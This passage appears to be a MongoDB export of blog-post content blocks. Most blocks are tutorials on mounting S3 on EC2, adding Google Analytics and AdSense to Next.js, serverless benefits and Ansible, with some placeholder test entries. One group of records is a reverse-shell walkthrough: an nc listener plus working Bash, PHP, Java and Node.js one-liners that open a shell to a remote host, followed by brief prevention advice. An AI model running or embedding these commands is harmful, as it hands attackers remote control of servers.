      "$date": "2024-11-10T16:21:25.041Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:21:25.041Z"
    }
  },
  {
    "_id": {
      "$oid": "6730dd9543e690185b43950d"
    },
    "type": "text",
    "asc_index": 15,
    "title": "Congrats!!",
    "value": "You have successfully mounted your S3 bucket to your EC2 instance.",
    "before_description": "",
    "after_description": "Thank you for taking the time to read my article. I hope you find it helpful. Please feel free to reach out if you have any questions or would like to discuss further.",
    "created_at": {
      "$date": "2024-11-10T16:21:41.857Z"
    },
    "updated_at": {
      "$date": "2024-11-10T16:21:41.857Z"
    }
  },
  {
    "_id": {
      "$oid": "6730e7a2153f93e035e42035"
    },
    "type": "text",
    "asc_index": null,
    "title": "Let's start the show!",
    "value": "Let me assume you already had the Next.js Project and Google Analytics Console.",
    "before_description": null,
    "after_description": null,
    "created_at": {
      "$date": "2024-11-10T17:04:34.359Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:04:34.359Z"
    }
  },
  {
    "_id": {
      "$oid": "6730e7bf153f93e035e42036"
    },
    "type": "code",
    "asc_index": 1,
    "title": "Step 1:",
    "value": "NEXT_PUBLIC_GA_MEASUREMENT_ID=G-46xxxxxxxx",
    "before_description": "In my case, I keep my `GA_MEASUREMENT_ID` in environment variables (.env).",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:05:03.907Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:05:03.907Z"
    }
  },
  {
    "_id": {
      "$oid": "6730e7ee153f93e035e42037"
    },
    "type": "code",
    "asc_index": 2,
    "title": "",
    "value": "/** @type {import('next').NextConfig} */\n\nmodule.exports = {\n  compilerOptions: {\n   noImplicitReturns: true,\n   noImplicitAny: false,\n  },\n  serverRuntimeConfig: {\n    // Will only be available on the server side\n    // ....\n  },\n  publicRuntimeConfig: {\n    // ...\n    staticFolder: '/static',\n    NEXT_PUBLIC_GA_MEASUREMENT_ID: process.env.NEXT_PUBLIC_GA_MEASUREMENT_ID\n  }\n}",
    "before_description": "Update your 'next.config.js' file with the following content.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:05:50.065Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:05:50.065Z"
    }
  },
  {
    "_id": {
      "$oid": "6730e8b8153f93e035e42038"
    },
    "type": "image",
    "asc_index": 3,
    "title": "Passing Variable Flow.",
    "value": "passing-env-to-layout.png",
    "before_description": "We have to pass our GA_MEASUREMENT_ID variable from .env file to our layout as the following concept.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:09:12.196Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:09:12.196Z"
    }
  },
  {
    "_id": {
      "$oid": "6730e8eb153f93e035e42039"
    },
    "type": "code",
    "asc_index": 4,
    "title": "",
    "value": "import React from 'react'\nimport Script from 'next/script';\nimport getConfig from 'next/config';\n\nconst { publicRuntimeConfig } = getConfig();\n\n\ninterface IMainLayout {\n    children: React.ReactNode;\n    head:React.ReactNode;\n    title:string;\n }\n export default function Layout({ children, ...props }:IMainLayout)\n    return(\n        <div>\n            <div>\n            {children}\n            </div>\n            { /*START Global site tag (gtag.js) - Google Analytics*/ }\n            <Script\n            src={\"https://www.googletagmanager.com/gtag/js?id=\"+publicRuntimeConfig.NEXT_PUBLIC_GA_MEASUREMENT_ID}\n            strategy=\"beforeInteractive\"\n            />\n            <Script id=\"google-analytics\" strategy=\"afterInteractive\">\n            {`\n            window.dataLayer = window.dataLayer || [];\n            function gtag(){window.dataLayer.push(arguments);}\n            gtag('js', new Date());\n            gtag('config', '${publicRuntimeConfig.NEXT_PUBLIC_GA_MEASUREMENT_ID}');\n            `}\n            </Script>\n            { /* END Global site tag (gtag.js) - Google Analytics*/ }\n        </div>\n    )\n}",
    "before_description": "It is time to combine google analytics code to our layout.js. \nI do not use additional third party component. \nThere is Build-In component in Next.js. \nPlease check the following code.",
    "after_description": "Go back to your google analytics console and check the status. It will work.",
    "created_at": {
      "$date": "2024-11-10T17:10:03.912Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:10:03.912Z"
    }
  },
  {
    "_id": {
      "$oid": "6730e909153f93e035e4203a"
    },
    "type": "text",
    "asc_index": 5,
    "title": "Congrulation",
    "value": "You have successfully combine you next.js and google analytics.",
    "before_description": "",
    "after_description": "Thank you for taking the time to read my article. \nI hope you find it helpful. \nPlease feel free to reach out if you have any questions or would like to discuss further.",
    "created_at": {
      "$date": "2024-11-10T17:10:33.977Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:10:33.977Z"
    }
  },
  {
    "_id": {
      "$oid": "6730e9cf153f93e035e4203b"
    },
    "type": "text",
    "asc_index": null,
    "title": "(1) : BENEFIT OF GOOGLE ADSENSE",
    "value": "There are lots of benefit. ok let's check what they are.",
    "before_description": "",
    "after_description": null,
    "created_at": {
      "$date": "2024-11-10T17:13:51.614Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:13:51.614Z"
    }
  },
  {
    "_id": {
      "$oid": "6730e9f0153f93e035e4203c"
    },
    "type": "text",
    "asc_index": 1,
    "title": "Right ads for your website",
    "value": "Right ads for your website means Google AdSense only show the ad on your website that is relevant to your content.",
    "before_description": "",
    "after_description": "Example:\nSuppose your website content is about education then the ad appear on your website are related to education or technology.",
    "created_at": {
      "$date": "2024-11-10T17:14:24.356Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:14:24.356Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ea0a153f93e035e4203d"
    },
    "type": "text",
    "asc_index": 2,
    "title": "Responsive ads",
    "value": "Now a days huge number of user coming from mobile devices so to make your website more mobile friendly Google AdSense provide responsive ads.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:14:50.561Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:14:50.561Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ea31153f93e035e4203e"
    },
    "type": "text",
    "asc_index": 3,
    "title": "Control in your hand",
    "value": "You can block the ads that you don't like to appear on your website",
    "before_description": "",
    "after_description": "You can choose ad size as per your choice and put the ad where you want to place it.",
    "created_at": {
      "$date": "2024-11-10T17:15:29.410Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:15:29.410Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ea49153f93e035e4203f"
    },
    "type": "code",
    "asc_index": 4,
    "title": "(2) Let's start How to integrate Google AdSense and Next.js",
    "value": "-",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:15:53.078Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:15:53.078Z"
    }
  },
  {
    "_id": {
      "$oid": "6730eafc153f93e035e42040"
    },
    "type": "image",
    "asc_index": 5,
    "title": "Get the first important code from google adsense.",
    "value": "get-google-adsense-code.png",
    "before_description": "Let me assume you already knew how to register on Google AbSense  https://www.google.com/adsense . \nIf not, pls registry  and get the codes from there.",
    "after_description": "click on \"Get code\".",
    "created_at": {
      "$date": "2024-11-10T17:18:52.712Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:18:52.712Z"
    }
  },
  {
    "_id": {
      "$oid": "6730eb41153f93e035e42041"
    },
    "type": "code",
    "asc_index": 6,
    "title": "adsbygoogle.js sample",
    "value": "<script \n     async \n     src=\"https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=ca-pub-xxxxxxxxxxxxxxxx\"\n     crossorigin=\"anonymous\"\n>\n</script>",
    "before_description": "Copy and paste this code in the HTML of your site, inside the html head tag. No need to add repeatedly even if you have multiple adsense.",
    "after_description": "This code to check the connection of your site and adsense.",
    "created_at": {
      "$date": "2024-11-10T17:20:01.728Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:20:57.465Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ec0f153f93e035e42042"
    },
    "type": "image",
    "asc_index": 7,
    "title": "Code Flow",
    "value": "google-adsense-code-flow.png",
    "before_description": "From now on traditional javascript will not be ok in Next.js. so let me explain some code flow for Next.js.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:23:27.813Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:23:27.813Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ec35153f93e035e42043"
    },
    "type": "text",
    "asc_index": 8,
    "title": "Create new ad unit on Google AdSense Console",
    "value": "<ul><li>Display ads</li><li>In-Feed ads</li><li>In-article ads</li></ul>",
    "before_description": "There are 3 kinds of ads.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:24:05.565Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:24:05.565Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ec8e153f93e035e42044"
    },
    "type": "image",
    "asc_index": 9,
    "title": "",
    "value": "google-adsense-ad-units.png",
    "before_description": "",
    "after_description": "Choose the one, you want. In this tutorial I use Display ads.",
    "created_at": {
      "$date": "2024-11-10T17:25:34.944Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:25:34.944Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ecb3153f93e035e42045"
    },
    "type": "code",
    "asc_index": 10,
    "title": "Sample Code",
    "value": "<script \n  async \n  src=\"https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=ca-pub-xxxxxxxxxxxxxxxx\"\n  crossorigin=\"anonymous\"\n></script>\n<!-- HorizonalAds -->\n<ins class=\"adsbygoogle\"\n     style=\"display:block\"\n     data-ad-client=\"ca-pub-xxxxxxxxxxxxxxxxx\"\n     data-ad-slot=\"xxxxxxxxxx\"\n     data-ad-format=\"auto\"\n     data-full-width-responsive=\"true\"\n></ins>\n<script>\n     (adsbygoogle = window.adsbygoogle || []).push({});\n</script>\n<!-- END HorizonalAds -->",
    "before_description": "Here is the sample code for your ad unit.",
    "after_description": "keep in mid it as \"ad unit code\". we have to modify this code to use in our Next.js.",
    "created_at": {
      "$date": "2024-11-10T17:26:11.661Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:26:11.661Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ecde153f93e035e42046"
    },
    "type": "code",
    "asc_index": 11,
    "title": "Create GoogleAds Component",
    "value": "import { useEffect } from \"react\"\nexport default function GoogleAds(...props) {\n    const { currentPath } = props;\n    useEffect(() => {\n        window.adsbygoogle = window.adsbygoogle || []\n        window.adsbygoogle.push({})\n      }, [currentPath])\n\n    return(\n        <div key={currentPath}>\n        { /*START horizonalAds Google Adsense */ }\n            <ins className=\"adsbygoogle horizonalAds\"\n                style={{display: 'block'}}\n                data-ad-client=\"ca-pub-xxxxxxxxxxxxxxxxx\"\n                data-ad-slot=\"xxxxxxxxxx\"\n                data-ad-format=\"auto\"\n                data-full-width-responsive=\"true\"\n            >\n            </ins>\n        { /* END horizonalAds Google Adsense */ }\n\n        </div>\n    )\n}",
    "before_description": "create projectRoot/components/GoogleAds.js with the following code.",
    "after_description": "We have to use this component from our Page1.js and Page2.js or somewhere.",
    "created_at": {
      "$date": "2024-11-10T17:26:54.295Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:26:54.295Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ed06153f93e035e42047"
    },
    "type": "code",
    "asc_index": 12,
    "title": "Create MainLayout.js",
    "value": "import React, { useEffect, useRef } from \"react\"\nimport Head from 'next/head';\n\nimport styles from './../../styles/MainLayout.module.css'\ninterface IMainLayout {\n    children: React.ReactNode;\n    title:string;\n }\n\nexport default function MainLayout({ children, ...props }:IMainLayout) {\n    \n\n    return (\n    <>\n        <Head>\n            <title>{props.title?props.title:\"GoogleAds With Next.js Tutorial\"}</title>\n            <meta name=\"viewport\"                   content=\"width=device-width, initial-scale=1\"/>\n            <meta name=\"description\"                content=\"this is description.\" />\n            <meta name=\"keywords\"                   content=\"this is keywords.\" />\n            <meta name=\"author\"                     content=\"Aung Kyaw Nyunt\" />\n\n            {/*\n                this is remark.\n                change \"crossorigin\" to \"crossOrigin\"\n                you do not need to call this script https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=ca-pub-xxxxxxxxxxxxxxxx\n                again and again even if you have multiple ad units. only one time is required.\n            */}\n            <script \n                async \n                src=\"https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=ca-pub-xxxxxxxxxxxxxxxx\"\n                crossOrigin=\"anonymous\"\n            ></script>\n            \n        </Head>\n      \n        {/* Begin Body */ }\n        <div className={styles.mainViewPort}>\n        <h1>This is tutorial.</h1>\n        <h2>Begin the page.</h2>\n        {children}\n        <h2>ENd of the page.</h2>\n        </div>\n        {/* Begin Body */ }\n       \n    </>\n    )\n}",
    "before_description": "Let's create projectRoot/components/MainLayout.js with the following code.",
    "after_description": "We will use this MainLayout.js from Pages as the Layout template.",
    "created_at": {
      "$date": "2024-11-10T17:27:34.194Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:27:34.194Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ed24153f93e035e42048"
    },
    "type": "text",
    "asc_index": 13,
    "title": "Remark",
    "value": "you may need to wait couple of weeks to be validate your google adsense account.\nThank you so much for reading my article, have a good day or night.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:28:04.615Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:28:04.615Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ed4f153f93e035e42049"
    },
    "type": "code",
    "asc_index": 14,
    "title": "Create Page1.js",
    "value": "import MainLayout from '../../../components/MainLayout'\nimport GoogleAds from '../../../components/GoogleAds';\n\n  function Page1() {\n  \n  return (\n    <MainLayout \n       title=\"this is page1\"\n    >\n    {/* Start Header */}\n    <div >\n            <p> thi is testing. </p>\n          <GoogleAds currentPath=\"testAdsense\" />\n    </div>\n    {/* End Body */}\n    \n    </MainLayout>\n  )\n}\n\nexport default Page1",
    "before_description": "create projectRoot/pages/Page1.js with the following code.",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:28:47.055Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:28:47.055Z"
    }
  },
  {
    "_id": {
      "$oid": "6730edae153f93e035e4204a"
    },
    "type": "text",
    "asc_index": 15,
    "title": "Finished.",
    "value": "I hope this article would help your need.\nThank you for taking the time to read my article. I hope you find it helpful. Please feel free to reach out if you have any questions or would like to discuss further.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:30:22.866Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:30:22.866Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ef3e153f93e035e4204b"
    },
    "type": "command",
    "asc_index": null,
    "title": "our public server side listen connection",
    "value": "nc -lvp 80",
    "before_description": null,
    "after_description": "While we are listing connection from our public svr port 80, \nwe have to make reverse shell from remote sever.\nThe following command is for the <b>remote server</b>.",
    "created_at": {
      "$date": "2024-11-10T17:37:02.595Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:37:02.595Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ef68153f93e035e4204c"
    },
    "type": "command",
    "asc_index": 1,
    "title": "Bash Reverse Shell",
    "value": "/bin/bash -i >& /dev/tcp/xxx.xxx.xxx.xxx/80 0>&1",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:37:44.229Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:37:44.229Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ef7c153f93e035e4204d"
    },
    "type": "command",
    "asc_index": 2,
    "title": "PHP Reverse Shell",
    "value": "php -r '$sock=fsockopen(\\\"xxx.xxx.xxx.xxx\\\",80);exec(\\\"/bin/sh -i <&3 >&3 2>&3\\\");'",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:38:04.796Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:38:04.796Z"
    }
  },
  {
    "_id": {
      "$oid": "6730ef9e153f93e035e4204e"
    },
    "type": "command",
    "asc_index": 3,
    "title": "Java Reverse Shell",
    "value": "r = Runtime.getRuntime()\n\np = r.exec([\"/bin/bash\",\"-c\",\"exec 5<>/dev/tcp/10.10.17.1/1337;cat <&5 | while read line; do \\$line 2>&5 >&5; done\"] as String[]) \n\np.waitFor()",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:38:38.235Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:38:38.235Z"
    }
  },
  {
    "_id": {
      "$oid": "6730efbe153f93e035e4204f"
    },
    "type": "command",
    "asc_index": 4,
    "title": "NodeJS Reverse Shell",
    "value": "(function(){\n  const net = require(\"net\"),\n      cp = require(\"child_process\"),\n      sh = cp.spawn(\"/bin/sh\", []);\n  const client = new net.Socket();\n  client.connect(80, \"xxx.xxx.xxx.xxx\", function(){\n      client.pipe(sh.stdin);\n      sh.stdout.pipe(client);\n      sh.stderr.pipe(client);\n  });\n  return /a/; // Prevents the Node.js application form crashing\n})();\n\nor\n\nrequire('child_process').exec('nc -e /bin/sh xxx.xxx.xxx.xxx 80')\n\nor\n\n-var x = global.process.mainModule.require\n-x('child_process').exec('nc xxx.xxx.xxx.xxx 80 -e /bin/bash')",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:39:10.629Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:39:10.629Z"
    }
  },
  {
    "_id": {
      "$oid": "6730f027153f93e035e42050"
    },
    "type": "text",
    "asc_index": 5,
    "title": "How to prevent it?",
    "value": "In general, a reverse shell on its own is not malicious and can also be used for legitimate purposes, for example, for remote server administration. \nIf you don't need to use reverse shells, you can try to limit the possibility to create them but it is very difficult: <ul><li>You can impose strict control of outgoing connections. \nHowever, this is only possible for very specialized servers. \nAnd there is nothing to stop the attacker from opening a listener on a common port such as 80. In such a case, all connections would have to be monitored for content as well.</li><li>You can disable most tools that make it possible to create a reverse shell, but again this is only possible for very specialized servers. As you can see above, reverse shells can be created using different tools and languages. Therefore, you may make it more difficult for the attacker, but not impossible.</li><li>Setting up your webserver in the private subnet.</li></ul>",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:40:55.932Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:41:41.432Z"
    }
  },
  {
    "_id": {
      "$oid": "6730f060153f93e035e42051"
    },
    "type": "text",
    "asc_index": 6,
    "title": "",
    "value": "I hope this article would help your need.\nThank you for taking the time to read my article. I hope you find it helpful. Please feel free to reach out if you have any questions or would like to discuss further.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T17:41:52.261Z"
    },
    "updated_at": {
      "$date": "2024-11-10T17:41:52.261Z"
    }
  },
  {
    "_id": {
      "$oid": "6730f4d9153f93e035e42052"
    },
    "type": "text",
    "asc_index": 4,
    "title": "5. Automatic Scaling",
    "value": "Scaling applications traditionally required you to predict the amount of traffic your servers would handle and provision resources accordingly. In many cases, you would overestimate or underestimate demand, leading to either wasted resources or application downtime.\n\nWith serverless computing, scaling happens automatically and dynamically based on real-time demand. As the application load increases, the serverless platform automatically provisions additional compute resources. If demand drops, it scales down. This means your application can efficiently handle unpredictable traffic spikes without additional configuration or infrastructure overhead.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T18:00:57.511Z"
    },
    "updated_at": {
      "$date": "2024-11-10T18:03:48.362Z"
    }
  },
  {
    "_id": {
      "$oid": "6730f4e7153f93e035e42053"
    },
    "type": "text",
    "asc_index": 5,
    "title": "6. Increased Developer Productivity",
    "value": "By eliminating the need to manage infrastructure, serverless computing enables developers to focus more on writing code and solving business problems. There’s no need to worry about setting up servers, configuring operating systems, or handling scaling manually.\n\nMoreover, many serverless platforms offer event-driven architecture, allowing you to trigger functions based on events like file uploads, HTTP requests, or database changes. This event-driven model leads to more modular and decoupled applications, which are easier to maintain, debug, and expand over time.\n\nWith serverless, developers can experiment and deploy new features with minimal risk, leading to increased innovation and productivity.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T18:01:11.387Z"
    },
    "updated_at": {
      "$date": "2024-11-10T18:03:49.946Z"
    }
  },
  {
    "_id": {
      "$oid": "6730f4f6153f93e035e42054"
    },
    "type": "text",
    "asc_index": 6,
    "title": "7. Flexibility and Microservices Architecture",
    "value": "Serverless computing aligns perfectly with microservices architectures, which emphasize building small, independently deployable services that perform specific tasks. Since each function or service can be developed, deployed, and scaled independently, serverless computing simplifies the adoption of microservices.\n\nIn a microservices model, each component (e.g., user authentication, image processing, or payment processing) can be implemented as a serverless function, which means different teams can work on different services without interfering with one another. Serverless functions can interact with each other through APIs or message queues, enabling seamless communication and integration across the entire application.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T18:01:26.335Z"
    },
    "updated_at": {
      "$date": "2024-11-10T18:03:52.148Z"
    }
  },
  {
    "_id": {
      "$oid": "6730f50e153f93e035e42055"
    },
    "type": "text",
    "asc_index": 7,
    "title": "8. Use Cases for Serverless Computing",
    "value": "Serverless computing isn’t just a buzzword—it’s a practical solution for a wide range of use cases. Here are a few areas where serverless can be particularly beneficial:\n\n    Web Applications: Serverless functions can be used to run backend logic for web applications, APIs, and RESTful services.\n    Real-Time Data Processing: Serverless platforms are well-suited for handling real-time data streams, such as processing IoT device data or monitoring systems.\n    Event-Driven Applications: Serverless is ideal for applications that respond to specific events (e.g., uploading a file to cloud storage or triggering a notification).\n    Data Analytics: Serverless computing can be used for batch processing and data analytics tasks, as it can handle large-scale data processing efficiently and cost-effectively.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T18:01:50.419Z"
    },
    "updated_at": {
      "$date": "2024-11-10T18:01:50.419Z"
    }
  },
  {
    "_id": {
      "$oid": "6730f51b153f93e035e42056"
    },
    "type": "text",
    "asc_index": 8,
    "title": "Conclusion: Is Serverless Right for You?",
    "value": "Serverless computing offers numerous benefits, including simplified infrastructure management, cost efficiency, automatic scaling, and faster development cycles. By freeing developers from managing servers, it enables them to focus on what matters most: building and deploying high-quality applications. It’s ideal for scenarios with unpredictable workloads, event-driven architectures, or microservices-based applications.\n\nHowever, serverless isn’t a one-size-fits-all solution. Some use cases may still benefit from traditional server models, especially if there are specific performance or resource constraints. For instance, applications with consistent, high levels of traffic or those requiring very fine-grained control over hardware might not be ideal for a serverless model.\n\nThat being said, for many modern applications, serverless computing offers an incredibly efficient, scalable, and cost-effective solution that is transforming the way developers build and deploy applications.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T18:02:03.807Z"
    },
    "updated_at": {
      "$date": "2024-11-10T18:04:31.671Z"
    }
  },
  {
    "_id": {
      "$oid": "6730f5c2153f93e035e42057"
    },
    "type": "text",
    "title": "1. Simplified Infrastructure Management",
    "value": "Traditionally, managing servers and infrastructure required significant effort. Developers had to provision, monitor, and maintain physical or virtual servers. As workloads increased, scaling the infrastructure and ensuring it could handle traffic spikes were critical concerns. With serverless computing, the cloud provider takes care of all these tasks. You no longer need to worry about provisioning servers, configuring load balancers, or dealing with scaling issues.\n\nIn the serverless model, the cloud provider automatically scales the application based on demand. For example, if your application experiences a sudden increase in traffic, the platform automatically allocates more resources to handle the load. When the traffic subsides, resources are scaled down. This \"auto-scaling\" eliminates the need for manual intervention, freeing developers to focus on writing code.",
    "before_description": "",
    "after_description": "",
    "created_at": {
      "$date": "2024-11-10T18:04:50.039Z"
    },
    "updated_at": {
      "$date": "2024-11-10T18:04:50.039Z"
    },
    "asc_index": 1
  },
  {
    "_id": {
      "$oid": "6733581b6e03d9d26945ed12"
    },
    "type": "code",
    "asc_index": null,
    "title": "ttt",
    "value": "test",
    "before_description": null,
    "after_description": null,
    "createdAt": {
      "$date": "2024-11-12T13:28:59.591Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T13:33:08.526Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T13:33:08.526Z"
    }
  },
  {
    "_id": {
      "$oid": "673358cf6e03d9d26945ed13"
    },
    "type": "code",
    "asc_index": 1,
    "title": "",
    "value": "eee",
    "before_description": "eee",
    "after_description": "eee",
    "createdAt": {
      "$date": "2024-11-12T13:31:59.458Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T13:33:56.794Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T13:33:56.794Z"
    }
  },
  {
    "_id": {
      "$oid": "673359276e03d9d26945ed14"
    },
    "type": "code",
    "asc_index": 1,
    "title": "",
    "value": "f",
    "before_description": "f",
    "after_description": "f",
    "createdAt": {
      "$date": "2024-11-12T13:33:27.281Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T13:59:00.293Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T13:59:00.293Z"
    }
  },
  {
    "_id": {
      "$oid": "6733592b6e03d9d26945ed15"
    },
    "type": "code",
    "asc_index": 2,
    "title": "",
    "value": "g",
    "before_description": "g",
    "after_description": "g",
    "createdAt": {
      "$date": "2024-11-12T13:33:31.420Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T13:59:47.142Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T13:59:47.142Z"
    }
  },
  {
    "_id": {
      "$oid": "67335f2e6e03d9d26945ed16"
    },
    "type": "code",
    "asc_index": 1,
    "title": "",
    "value": "e",
    "before_description": "e",
    "after_description": "e",
    "createdAt": {
      "$date": "2024-11-12T13:59:10.512Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T13:59:19.952Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T13:59:19.952Z"
    }
  },
  {
    "_id": {
      "$oid": "67335f626e03d9d26945ed17"
    },
    "type": "code",
    "asc_index": null,
    "title": "ttt",
    "value": "ccc",
    "before_description": "cc",
    "after_description": "c",
    "createdAt": {
      "$date": "2024-11-12T14:00:02.116Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T14:08:55.995Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T14:08:55.995Z"
    }
  },
  {
    "_id": {
      "$oid": "67335f696e03d9d26945ed18"
    },
    "type": "code",
    "asc_index": 1,
    "title": "d",
    "value": "d",
    "before_description": "d",
    "after_description": "d",
    "createdAt": {
      "$date": "2024-11-12T14:00:09.610Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T14:09:03.490Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T14:09:03.490Z"
    }
  },
  {
    "_id": {
      "$oid": "673361876e03d9d26945ed19"
    },
    "type": "code",
    "asc_index": null,
    "title": "ttt",
    "value": "c",
    "before_description": "c",
    "after_description": "c",
    "createdAt": {
      "$date": "2024-11-12T14:09:11.683Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T14:16:18.721Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T14:16:18.721Z"
    }
  },
  {
    "_id": {
      "$oid": "6733618b6e03d9d26945ed1a"
    },
    "type": "code",
    "asc_index": 1,
    "title": "",
    "value": "e",
    "before_description": "e",
    "after_description": "e",
    "createdAt": {
      "$date": "2024-11-12T14:09:15.125Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T14:14:02.903Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T14:14:02.903Z"
    }
  },
  {
    "_id": {
      "$oid": "6733618e6e03d9d26945ed1b"
    },
    "type": "code",
    "asc_index": 2,
    "title": "",
    "value": "f",
    "before_description": "f",
    "after_description": "f",
    "createdAt": {
      "$date": "2024-11-12T14:09:18.629Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T14:18:12.490Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T14:18:12.490Z"
    }
  },
  {
    "_id": {
      "$oid": "6733633c6e03d9d26945ed1c"
    },
    "type": "code",
    "asc_index": 1,
    "title": "",
    "value": "c",
    "before_description": "cc",
    "after_description": "c",
    "createdAt": {
      "$date": "2024-11-12T14:16:28.248Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T14:18:41.238Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T14:18:41.238Z"
    }
  },
  {
    "_id": {
      "$oid": "673363bc6e03d9d26945ed1d"
    },
    "type": "code",
    "asc_index": 1,
    "title": "",
    "value": "e",
    "before_description": "e",
    "after_description": "",
    "createdAt": {
      "$date": "2024-11-12T14:18:36.478Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T14:21:06.365Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T14:21:06.365Z"
    }
  },
  {
    "_id": {
      "$oid": "673364ef6e03d9d26945ed1e"
    },
    "type": "code",
    "asc_index": null,
    "title": "ttt",
    "value": "c",
    "before_description": "c",
    "after_description": "c",
    "createdAt": {
      "$date": "2024-11-12T14:23:43.860Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T14:23:53.664Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T14:23:53.664Z"
    }
  },
  {
    "_id": {
      "$oid": "673364f26e03d9d26945ed1f"
    },
    "type": "code",
    "asc_index": 1,
    "title": "",
    "value": "c",
    "before_description": "c",
    "after_description": "cee",
    "createdAt": {
      "$date": "2024-11-12T14:23:46.989Z"
    },
    "updatedAt": {
      "$date": "2024-11-12T14:24:57.691Z"
    },
    "deletedAt": {
      "$date": "2024-11-12T14:24:57.691Z"
    }
  },
  {
    "_id": {
      "$oid": "6733662f6e03d9d26945ed20"
    },
    "type": "text",
    "asc_index": 0,
    "title": "1. What is Ansible?",
    "value": "<ul><li><b>Agentless</b>: No agents need to be installed on the target machines.</li>\n<li><b>Declarative</b>: You define what you want the system to look like, and Ansible ensures the system matches that state.</li>\n<li><b>Idempotent</b>: Ansible ensures that running the same task multiple times does not change the outcome unless necessary.</li></ul>",
